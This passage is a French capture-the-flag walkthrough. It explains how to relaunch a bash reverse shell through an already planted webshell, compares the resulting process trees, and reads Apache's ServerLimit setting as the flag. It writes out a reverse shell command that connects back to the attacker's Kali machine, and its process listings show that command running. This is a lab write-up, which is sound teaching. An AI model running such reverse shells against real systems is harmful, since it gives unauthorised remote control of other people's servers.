On quitte notre netcat avec un 'exit', ce qui débloque notre webshell.

On remet un nc en écoute sur le meme port sur notre kali.
On relance le même reverse shell bash via le webshell, avec un & à la fin.
````
bash -i >& /dev/tcp/IP_KALI/MON_PORT 0>&1 &
````

Le navigateur ne reste pas bloqué...

Dans le nc, regardons la différence avec et sans ce & :
````
ps xf
````
Les process bloqués s'affichent
````
32059 ?        S      0:00 /usr/sbin/httpd
15108 ?        S      0:00  \_ sh -c bash -i >& /dev/tcp/10.71.0.3/4452 0>&1
15110 ?        S      0:00      \_ bash -i
20741 ?        R      0:00          \_ ps xf
````
Les process avec un & s'affichent 
````
 3059 ?        S      0:00 /usr/sbin/httpd
30787 ?        Z      0:00  \_ [sh] <defunct>
  619 ?        S      0:00 bash -c bash -i >& /dev/tcp/10.71.0.3/4444 0>&1
  621 ?        S      0:00  \_ bash -i
````
Le process 30787 est terminé, il est en mode zombi. Il n'existe que pour garder une référence a ses childs.

Regardons la config d'apache pour voir combien de serveurs sont lancés en parallèle.
Suivant les distributions, le fichier de config est à un endroit différent : /etc/httpd/conf/httpd.conf (CentOS)
ou /etc/apache2/apache2.conf (Debian/Ubuntu).

Exemple: 
````
StartServers 2
ServerLimit 16
MaxClients 200
MinSpareThreads 25
MaxSpareThreads 75
ThreadsPerChild 25
````
Le serveur démarre avec 2 process httpds. Chacun lance 25 threads. 
Le nombre de connections simultanées est plafonnée à 200.
````
cat /etc/httpd/conf/httpd.conf | grep ServerLimit
````

Le flag est la valeur de ServerLimit sur ce serveur.
